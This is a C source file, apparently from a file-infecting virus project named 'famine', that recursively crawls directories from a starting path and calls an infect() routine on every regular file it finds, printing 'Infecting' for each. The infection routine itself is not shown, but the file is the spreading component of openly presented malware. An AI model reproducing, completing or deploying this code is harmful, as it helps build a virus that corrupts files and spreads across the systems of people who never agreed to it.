
#include "includes/famine.h"
#include <dirent.h>
#include <stdbool.h>
#include <stddef.h>
#include <stdio.h>
#include <sys/stat.h>
#include <stdlib.h>

static char *createNextLocation(const char *current_location, const char *to_go)
{
	char	*new_location = NULL;
	// Calculate the total size of our new string
	size_t	new_location_size = fn_strlen(current_location) + fn_strlen(to_go) + 1 + 1;

	if (!current_location || !to_go)
		return (NULL);
	// Allocate memory for the new string
	new_location = malloc(new_location_size * sizeof(char));
	if (!new_location)
		return (new_location);

	// 1 for the "/" between the current_location adn the to_go
	// 1 for the "\0" at the end
	snprintf(new_location, new_location_size, "%s/%s" , current_location, to_go);
	return (new_location);
}

/*
 * @name   getEntryType
 * @brief  Get the type of the entry
 * @return It return a t_entry_type with the corresponding type
 */
static t_entry_type	getEntryType(const char *filepath)
{
	struct stat st;

	if (lstat(filepath, &st) == -1)
		return (ENTRY_ERROR);
	if (S_ISLNK(st.st_mode))
		return (ENTRY_INVALID);
	if (S_ISREG(st.st_mode))
		return (ENTRY_REGULAR);
	if (S_ISDIR(st.st_mode))
		return (ENTRY_DIR);
	return (ENTRY_INVALID);
}

/*
 * @name   crawl
 * @brief  This function will search in every sub-directory recursively to find
 *         if there an ELF (both 32/64 bits there)
 * @return true if the function have it norrmal behiavor, false if a probleme happend
 */
t_crawling_status	crawl(char *current_location, size_t iteration)
{
	struct dirent		*de;
	DIR					*dir_ptr;
	char				*new_location = NULL;
	t_crawling_status	cr = CRAWLER_CONTINUE;

	if (iteration == MAX_RECURSION)
		return (CRAWLER_STOP);
	dir_ptr = opendir(current_location);
	if (!dir_ptr)
		return (CRAWLER_ERROR);

	while ((de = readdir(dir_ptr)))
	{
		if (fn_strcmp(de->d_name, ".") == 0 || fn_strcmp(de->d_name, "..") == 0)
			continue;
		new_location = createNextLocation(current_location, de->d_name);
		if (!new_location)
			goto epilogue;

		t_entry_type	type = getEntryType(new_location);
		if (type == ENTRY_DIR)
		{
			cr = crawl(new_location, iteration + 1);
			if (cr == CRAWLER_ERROR)
				goto epilogue;
		}
		else if (type == ENTRY_REGULAR)
		{
			printf("Infecting %s\n", de->d_name);
			infect(new_location);
		}
		if (new_location)
		{
			free(new_location);
			new_location = NULL;
		}
	}
	epilogue:
		closedir(dir_ptr);
		if (new_location)
		{
			free(new_location);
			new_location = NULL;
		}
	return (cr);
}
